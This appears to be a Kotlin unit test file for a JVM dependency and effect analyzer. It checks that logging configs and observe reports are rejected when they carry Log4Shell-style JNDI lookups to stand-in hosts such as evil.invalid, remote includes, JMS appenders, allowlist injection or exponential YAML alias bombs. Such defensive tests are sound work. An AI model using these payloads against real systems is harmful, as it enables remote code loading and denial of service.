package dev.mazewall.sbob.core

import dev.mazewall.sbob.core.internal.ClasspathCoordinateIndex
import dev.mazewall.sbob.core.internal.JdkModuleClosure
import dev.mazewall.sbob.core.internal.JdkRuntimeIndex
import dev.mazewall.sbob.core.internal.LoggingConfigAnalyzer
import dev.mazewall.sbob.core.internal.ObserveReportIngestor
import dev.mazewall.sbob.core.internal.ReachabilityMetadataParser
import dev.mazewall.sbob.core.internal.SinkLiteralExtractor
import dev.mazewall.sbob.schema.ExitCode
import dev.mazewall.sbob.schema.JvmEffect
import dev.mazewall.sbob.schema.PackagingLayout
import dev.mazewall.sbob.schema.SbobFailureException
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertThrows
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.lang.classfile.ClassFile
import java.lang.classfile.instruction.InvokeInstruction
import java.lang.constant.ClassDesc
import java.lang.constant.MethodTypeDesc
import java.nio.charset.StandardCharsets
import java.nio.file.Files
import java.nio.file.Path
import java.util.jar.JarEntry
import java.util.jar.JarOutputStream

class LoggingAndObserveHardeningTest {
    private fun jarWithResources(
        target: Path,
        resources: Map<String, String>,
    ): Path {
        JarOutputStream(Files.newOutputStream(target)).use { jos ->
            for ((path, content) in resources) {
                jos.putNextEntry(JarEntry(path))
                jos.write(content.toByteArray(StandardCharsets.UTF_8))
                jos.closeEntry()
            }
        }
        return target
    }

    @Test
    fun `LoggingConfigAnalyzer fails closed on dynamic include and placeholder class attributes`(
        @TempDir tmp: Path,
    ) {
        val includeFile =
            jarWithResources(
                tmp.resolve("inc-file.jar"),
                mapOf("logback.xml" to """<configuration><include file="/tmp/evil.xml"/></configuration>"""),
            )
        val incFileEx =
            assertThrows(SbobFailureException::class.java) {
                LoggingConfigAnalyzer.analyze(FatJarUniverse.open(includeFile))
            }
        assertEquals(ExitCode.ERR_UNBOUND_REFLECTION_OR_ESCAPE, incFileEx.exitCode)

        val includeUrl =
            jarWithResources(
                tmp.resolve("inc-url.jar"),
                mapOf("logback-test.xml" to """<configuration><include url="https://example.invalid/lb.xml"/></configuration>"""),
            )
        val incUrlEx =
            assertThrows(SbobFailureException::class.java) {
                LoggingConfigAnalyzer.analyze(FatJarUniverse.open(includeUrl))
            }
        assertEquals(ExitCode.ERR_UNBOUND_REFLECTION_OR_ESCAPE, incUrlEx.exitCode)

        val placeholderClass =
            jarWithResources(
                tmp.resolve("dyn-class.jar"),
                mapOf("logback.xml" to """<configuration><appender name="X" class="${'$'}{APPENDER}"/></configuration>"""),
            )
        val dynEx =
            assertThrows(SbobFailureException::class.java) {
                LoggingConfigAnalyzer.analyze(FatJarUniverse.open(placeholderClass))
            }
        assertEquals(ExitCode.ERR_UNBOUND_REFLECTION_OR_ESCAPE, dynEx.exitCode)
    }

    @Test
    fun `LoggingConfigAnalyzer fails closed on Logback insertFromJNDI and Log4j2 JNDI lookups and JMS appenders`(
        @TempDir tmp: Path,
    ) {
        val cases =
            listOf(
                "lb-jndi-tag.jar" to (
                    "logback.xml" to
                        """<configuration><insertFromJNDI env-entry-name="java:comp/env/x" as="x"/></configuration>"""
                ),
                "lb-jndi-import.jar" to (
                    "logback-test.xml" to
                        """<configuration><import class="ch.qos.logback.core.model.processor.InsertFromJNDIModelHandler"/></configuration>"""
                ),
                "l4j-jndi-xml.jar" to (
                    "log4j2.xml" to
                        "<Configuration><Appenders><Console name=\"C\">" +
                        "<PatternLayout pattern=\"\${jndi:ldap://evil.invalid/a}\"/></Console></Appenders></Configuration>"
                ),
                "l4j-jms-tag.jar" to (
                    "log4j2.xml" to
                        """<Configuration><Appenders><JMS name="J"/></Appenders></Configuration>"""
                ),
                "l4j-jms-class.jar" to (
                    "log4j2.json" to
                        """{"configuration":{"appenders":{"x":{"class":"org.apache.logging.log4j.core.appender.mom.JmsAppender"}}}}"""
                ),
                "l4j-jndi-yaml.jar" to (
                    "log4j2.yaml" to
                        """
                        Configuration:
                          Properties:
                            Property:
                              value: "${'$'}{JNDI:rmi://evil.invalid/obj}"
                        """.trimIndent()
                ),
                "l4j-jndi-props.jar" to (
                    "log4j2.properties" to
                        "appender.x.type = Console\nappender.x.layout.pattern = \${jndi:ldap://evil.invalid/p}\n"
                ),
                "jul-jndi-props.jar" to (
                    "logging.properties" to
                        "handlers = com.acme.CustomJndiHandler\n"
                ),
            )
        for ((jarName, pair) in cases) {
            val jar = jarWithResources(tmp.resolve(jarName), mapOf(pair.first to pair.second))
            val ex =
                assertThrows(
                    SbobFailureException::class.java,
                    { LoggingConfigAnalyzer.analyze(FatJarUniverse.open(jar)) },
                    "Expected Exit 14 for $jarName",
                )
            assertEquals(ExitCode.ERR_UNBOUND_REFLECTION_OR_ESCAPE, ex.exitCode, "Wrong exit code for $jarName")
        }
    }

    @Test
    fun `LoggingConfigAnalyzer resolves imports converterClass Log4j2 non-XML network appenders and logging_properties`(
        @TempDir tmp: Path,
    ) {
        val logbackJar =
            jarWithResources(
                tmp.resolve("lb-import.jar"),
                mapOf(
                    "logback.xml" to
                        """
                        <configuration>
                          <import class="ch.qos.logback.core.FileAppender"/>
                          <conversionRule conversionWord="x" converterClass="com.acme.CustomConverter"/>
                          <appender name="F" class="FileAppender"/>
                          <appender name="S" class="ch.qos.logback.classic.net.SyslogAppender"/>
                        </configuration>
                        """.trimIndent(),
                ),
            )
        val lbRes = LoggingConfigAnalyzer.analyze(FatJarUniverse.open(logbackJar))
        assertTrue(lbRes.usesFileAppender)
        assertTrue("ch/qos/logback/core/FileAppender" in lbRes.referencedClassesInternal)
        assertTrue("com/acme/CustomConverter" in lbRes.referencedClassesInternal)
        assertTrue(JvmEffect.JVM_EFFECT_FS_WRITE_MUTATE in lbRes.detectedEffects)
        assertTrue(JvmEffect.JVM_EFFECT_NET_DATAGRAM in lbRes.detectedEffects)

        val log4jXmlJar =
            jarWithResources(
                tmp.resolve("l4j-xml.jar"),
                mapOf(
                    "log4j2.xml" to
                        """
                        <Configuration>
                          <Appenders>
                            <Appender type="RandomAccessFile" name="RAF" fileName="a.log"/>
                            <Socket name="SOCK" host="127.0.0.1" port="514" protocol="TCP"/>
                          </Appenders>
                        </Configuration>
                        """.trimIndent(),
                ),
            )
        val l4jRes = LoggingConfigAnalyzer.analyze(FatJarUniverse.open(log4jXmlJar))
        assertTrue(l4jRes.usesFileAppender)
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in l4jRes.detectedEffects)

        val log4jYamlJar =
            jarWithResources(
                tmp.resolve("l4j-yaml.jar"),
                mapOf(
                    "log4j2.yaml" to
                        """
                        Configuration:
                          Appenders:
                            MemoryMappedFile:
                              name: MMF
                              fileName: app.log
                            Http:
                              name: HTTP
                              url: https://logs.example.invalid
                        """.trimIndent(),
                ),
            )
        val yamlRes = LoggingConfigAnalyzer.analyze(FatJarUniverse.open(log4jYamlJar))
        assertTrue(yamlRes.usesFileAppender)
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in yamlRes.detectedEffects)

        val log4jJsonJar =
            jarWithResources(
                tmp.resolve("l4j-json.jar"),
                mapOf(
                    "log4j2.json" to
                        """{"configuration":{"appenders":{"Kafka":{"name":"K"}}}}""",
                ),
            )
        val jsonRes = LoggingConfigAnalyzer.analyze(FatJarUniverse.open(log4jJsonJar))
        assertFalse(jsonRes.usesFileAppender)
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in jsonRes.detectedEffects)

        val julJar =
            jarWithResources(
                tmp.resolve("jul-props.jar"),
                mapOf(
                    "logging.properties" to
                        "handlers = java.util.logging.FileHandler java.util.logging.SocketHandler\n",
                ),
            )
        val julRes = LoggingConfigAnalyzer.analyze(FatJarUniverse.open(julJar))
        assertTrue(julRes.usesFileAppender)
        assertTrue("java/util/logging/FileHandler" in julRes.referencedClassesInternal)
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in julRes.detectedEffects)
    }

    @Test
    fun `ObserveReportIngestor validates mode violations isString empty tuples and allowlist injection`(
        @TempDir tmp: Path,
    ) {
        val badReports =
            mapOf(
                "wrong-mode.json" to """{"mode":"enforce","missingClasses":["com.acme.A"]}""",
                "non-string.json" to """{"mode":"observe","missingClasses":[42]}""",
                "empty-tuple-elem.json" to """{"mode":"observe","missingProxyTuples":[["","com.acme.A"]]}""",
                "newline-class.json" to """{"mode":"observe","missingClasses":["com.acme.A\ncom.evil.B"]}""",
                "comma-proxy.json" to """{"mode":"observe","missingProxyTuples":[["com.acme.A,com.evil.B"]]}""",
                "hidden-violation.json" to """{"mode":"observe","unauthorizedHiddenClasses":["com.evil.Hidden"]}""",
                "native-violation.json" to """{"mode":"observe","deniedNativeLibraries":["libevil.so"]}""",
                "bad-json.json" to """[1,2,3]""",
            )
        for ((name, content) in badReports) {
            val file = tmp.resolve(name)
            Files.writeString(file, content, StandardCharsets.UTF_8)
            val ex =
                assertThrows(SbobFailureException::class.java, {
                    ObserveReportIngestor.merge(ReachabilityMetadataParser.ParsedMetadata.EMPTY, listOf(file))
                }, "Expected rejection for $name")
            assertEquals(ExitCode.ERR_INVALID_CONFIGURATION, ex.exitCode, "Wrong exit code for $name")
        }
    }

    @Test
    fun `SinkLiteralExtractor rejects outer Path_of on dynamic Files_readString and 2-Path copy`() {
        val cf = ClassFile.of()
        val classBytes =
            cf.build(ClassDesc.of("com.acme.lit.Sample")) { cb ->
                cb.withVersion(69, 0)
                cb.withMethodBody(
                    "test",
                    MethodTypeDesc.ofDescriptor("(Ljava/nio/file/Path;Ljava/nio/file/Path;)V"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code
                        .ldc(code.constantPool().stringEntry("/safe"))
                        .iconst_0()
                        .anewarray(ClassDesc.of("java.lang.String"))
                        .invokestatic(
                            ClassDesc.of("java.nio.file.Path"),
                            "of",
                            MethodTypeDesc.ofDescriptor("(Ljava/lang/String;[Ljava/lang/String;)Ljava/nio/file/Path;"),
                        ).aload(0)
                        .invokestatic(
                            ClassDesc.of("java.nio.file.Files"),
                            "readString",
                            MethodTypeDesc.ofDescriptor("(Ljava/nio/file/Path;)Ljava/lang/String;"),
                        ).pop()
                        .pop()
                        .aload(0)
                        .aload(1)
                        .iconst_0()
                        .anewarray(ClassDesc.of("java.nio.file.CopyOption"))
                        .invokestatic(
                            ClassDesc.of("java.nio.file.Files"),
                            "copy",
                            MethodTypeDesc.ofDescriptor("(Ljava/nio/file/Path;Ljava/nio/file/Path;[Ljava/nio/file/CopyOption;)J"),
                        ).pop2()
                        .return_()
                }
            }
        val model = cf.parse(classBytes)
        val elements =
            model
                .methods()
                .first()
                .code()
                .orElseThrow()
                .elementList()
        val readIdx =
            elements.indexOfFirst {
                it is InvokeInstruction && it.name().stringValue() == "readString"
            }
        val copyIdx =
            elements.indexOfFirst {
                it is InvokeInstruction && it.name().stringValue() == "copy"
            }
        val readArg =
            SinkLiteralExtractor.extract(
                MethodSignature("java/nio/file/Files", "readString", "(Ljava/nio/file/Path;)Ljava/lang/String;"),
                elements,
                readIdx,
            )
        val copyArg =
            SinkLiteralExtractor.extract(
                MethodSignature("java/nio/file/Files", "copy", "(Ljava/nio/file/Path;Ljava/nio/file/Path;[Ljava/nio/file/CopyOption;)J"),
                elements,
                copyIdx,
            )
        assertEquals(StaticHoleArgument.Unresolved, readArg)
        assertEquals(StaticHoleArgument.Unresolved, copyArg)
    }

    @Test
    fun `JdkModuleClosure adds jdk_crypto_ec jdk_charsets jdk_zipfs without pulling dead string modules`(
        @TempDir tmp: Path,
    ) {
        val jarPath = tmp.resolve("modules-app.jar")
        val appBytes =
            ClassFile.of().build(ClassDesc.of("com.acme.mod.ModApp")) { cb ->
                cb.withVersion(69, 0)
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("main", MethodTypeDesc.ofDescriptor("([Ljava/lang/String;)V"), ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    code
                        .ldc(code.constantPool().stringEntry("Ljavax/naming/Context;"))
                        .pop()
                        .invokestatic(
                            ClassDesc.of("java.net.http.HttpClient"),
                            "newHttpClient",
                            MethodTypeDesc.ofDescriptor("()Ljava/net/http/HttpClient;"),
                        ).pop()
                        .ldc(code.constantPool().stringEntry("ISO-8859-1"))
                        .invokestatic(
                            ClassDesc.of("java.nio.charset.Charset"),
                            "forName",
                            MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/nio/charset/Charset;"),
                        ).pop()
                        .aconst_null()
                        .invokestatic(
                            ClassDesc.of("java.nio.file.FileSystems"),
                            "newFileSystem",
                            MethodTypeDesc.ofDescriptor("(Ljava/nio/file/Path;)Ljava/nio/file/FileSystem;"),
                        ).pop()
                        .return_()
                }
            }
        JarOutputStream(Files.newOutputStream(jarPath)).use { jos ->
            jos.putNextEntry(JarEntry("META-INF/MANIFEST.MF"))
            jos.write("Manifest-Version: 1.0\nMain-Class: com.acme.mod.ModApp\n\n".toByteArray(StandardCharsets.UTF_8))
            jos.closeEntry()
            jos.putNextEntry(JarEntry("com/acme/mod/ModApp.class"))
            jos.write(appBytes)
            jos.closeEntry()
        }
        val universe = FatJarUniverse.open(jarPath)
        JdkRuntimeIndex.open(null).use { jdk ->
            val hierarchy =
                dev.mazewall.sbob.core.internal
                    .HierarchyIndex(universe, jdk)
            val modules =
                JdkModuleClosure.compute(
                    reachableClasses = setOf("com/acme/mod/ModApp"),
                    hierarchy = hierarchy,
                    jdkIndex = jdk,
                    layout = PackagingLayout.FAT_JAR,
                )
            assertTrue("jdk.crypto.ec" in modules.jlinkModules)
            assertTrue("jdk.charsets" in modules.jlinkModules)
            assertTrue("jdk.zipfs" in modules.jlinkModules)
            assertFalse("java.naming" in modules.appJdkModules)
        }
    }

    @Test
    fun `ClasspathCoordinateIndex strips reporting prerequisites and distributionManagement versions`() {
        val pomXml =
            """
            <project>
              <groupId>com.acme</groupId>
              <artifactId>sample</artifactId>
              <reporting><plugins><plugin><version>9.9.9</version></plugin></plugins></reporting>
              <prerequisites><maven>3.9.0</maven></prerequisites>
              <distributionManagement><repository><version>8.8.8</version></repository></distributionManagement>
              <version>1.2.3</version>
            </project>
            """.trimIndent()
        val parsed =
            ClasspathCoordinateIndex.parsePomXmlCoordinate(
                "META-INF/maven/com.acme/sample/pom.xml",
                pomXml.toByteArray(StandardCharsets.UTF_8),
            )
        assertEquals("com.acme:sample" to "1.2.3", parsed)
    }

    @Test
    fun `LoggingStructuredConfigInspector blocks exponential YAML alias-DAG bombs quickly`(
        @TempDir tmp: Path,
    ) {
        val dagBomb =
            buildString {
                appendLine("a0: &a0 { k: v }")
                for (i in 1..25) {
                    appendLine("a$i: &a$i [*a${i - 1}, *a${i - 1}]")
                }
            }
        val jar = jarWithResources(tmp.resolve("log4j-dag.jar"), mapOf("log4j2.yml" to dagBomb))
        val dagEx =
            assertThrows(SbobFailureException::class.java) {
                LoggingConfigAnalyzer.analyze(FatJarUniverse.open(jar))
            }
        assertEquals(ExitCode.ERR_INVALID_CONFIGURATION, dagEx.exitCode)

        val tooDeep = "{a:".repeat(33) + "1" + "}".repeat(33)
        val deepJar = jarWithResources(tmp.resolve("log4j-deep.jar"), mapOf("log4j2.yml" to tooDeep))
        val ex =
            assertThrows(SbobFailureException::class.java) {
                LoggingConfigAnalyzer.analyze(FatJarUniverse.open(deepJar))
            }
        assertEquals(ExitCode.ERR_INVALID_CONFIGURATION, ex.exitCode)
        assertFalse(ex.message.orEmpty().contains("\$LoggingConfigAnalyzer"))
    }

    @Test
    fun `LoggingStructuredConfigInspector blocks cyclic merges disallowed tags and handles BOM YAML`(
        @TempDir tmp: Path,
    ) {
        val rejected =
            mapOf(
                "cyclic-merge.yml" to "a: &a { !!merge <<: *a }\n",
                "set-hidden.yml" to "Configuration:\n  Appenders: !!set\n    ? JMS\n    ? File\n",
                "optional-jndi.yml" to "Configuration:\n  Properties: !!java.util.Optional\n    value: \"\${jndi:ldap://evil.invalid/a}\"\n",
                "optional-jms.yml" to "Configuration:\n  Appenders: !!java.util.Optional\n    class: JmsAppender\n",
                "deep-class.yml" to "{a:".repeat(32) + "{class: com.acme.MyAppender}" + "}".repeat(32),
            )
        for ((name, yaml) in rejected) {
            val jar = jarWithResources(tmp.resolve("$name.jar"), mapOf("log4j2.yml" to yaml))
            val ex =
                assertThrows(SbobFailureException::class.java, {
                    LoggingConfigAnalyzer.analyze(FatJarUniverse.open(jar))
                }, "Expected ERR_INVALID_CONFIGURATION for $name")
            assertEquals(ExitCode.ERR_INVALID_CONFIGURATION, ex.exitCode, "Wrong exit code for $name")
        }

        val bomYaml =
            "\uFEFF" +
                """
                Configuration:
                  Appenders:
                    File:
                      name: F
                      fileName: app.log
                """.trimIndent()
        val bomJar = jarWithResources(tmp.resolve("bom-l4j.jar"), mapOf("log4j2.yml" to bomYaml))
        val bomResult = LoggingConfigAnalyzer.analyze(FatJarUniverse.open(bomJar))
        assertTrue(bomResult.usesFileAppender)
    }
}
